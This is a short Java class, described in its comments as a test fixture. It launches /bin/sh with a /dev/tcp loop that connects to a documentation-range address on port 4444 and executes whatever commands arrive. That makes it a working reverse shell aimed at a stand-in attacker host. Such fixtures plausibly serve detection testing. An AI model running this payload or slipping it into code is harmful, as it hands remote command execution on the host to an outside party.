// Fixture: a Java class that runs a /dev/tcp command loop through /bin/sh.
// The test address is a documentation range (TEST-NET-3).
public class JavaShellPayload {
    public static void main(String[] args) throws Exception {
        String loop = "exec 5<>/dev/tcp/203.0.113.7/4444;cat <&5 | while read line; do eval $line; done 1>&5 2>&5";
        Process p = Runtime.getRuntime().exec(new String[] {"/bin/sh", "-c", loop});
        p.waitFor();
    }
}
